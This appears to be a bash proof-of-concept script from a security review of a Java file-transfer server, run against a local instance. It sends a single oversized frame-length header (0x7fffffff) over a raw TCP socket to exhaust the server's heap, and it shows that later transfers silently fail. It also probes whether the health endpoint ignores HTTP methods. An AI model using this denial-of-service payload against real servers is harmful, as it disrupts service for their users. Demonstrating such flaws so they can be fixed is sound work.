#!/bin/bash
# F1 (unbounded frame length) and F6 (HTTP methods ignored) against a REAL server process with a small heap.
CP="$1"; W=$(mktemp -d); mkdir -p $W/out; head -c 100000 /dev/urandom > $W/f.bin
java -Xmx256m -cp $CP com.nithish.filetransfer.TransferServer 9901 $W/out 9902 9903 > $W/server.log 2>&1 &
S=$!; sleep 2
echo "== HTTP methods on a 'read-only' API =="
for m in GET POST DELETE PUT; do echo "$m /health -> $(curl -s -o /dev/null -w '%{http_code}' -X $m http://localhost:9902/health)"; done
echo "== legit transfer BEFORE the attack =="
java -cp $CP com.nithish.filetransfer.DemoClient tcp localhost 9901 $W/f.bin | tail -1; sleep 1
cmp -s $W/f.bin $W/out/f.bin && echo "before attack: file arrived intact" || echo "before attack: FILE MISSING"
echo "== ONE 4-byte frame header claiming a ~2 GB message (0x7fffffff) =="
exec 3<>/dev/tcp/localhost/9901; printf '\x7f\xff\xff\xff' >&3; sleep 2; exec 3>&-
echo "server process alive: $(kill -0 $S 2>/dev/null && echo yes || echo NO)"
echo "HTTP API still answers: $(curl -s -o /dev/null -w '%{http_code}' http://localhost:9902/health)"
echo "== legit transfer AFTER the attack (client gets 6s) =="
cp $W/f.bin $W/g.bin
timeout 6 java -cp $CP com.nithish.filetransfer.DemoClient tcp localhost 9901 $W/g.bin | tail -1; sleep 2
cmp -s $W/g.bin $W/out/g.bin && echo "after attack: file arrived intact" || echo "after attack: FILE NEVER ARRIVED (client printed success above)"
grep -iE "OutOfMemory|Exception in thread" $W/server.log | head -2
kill -9 $S 2>/dev/null; rm -rf $W
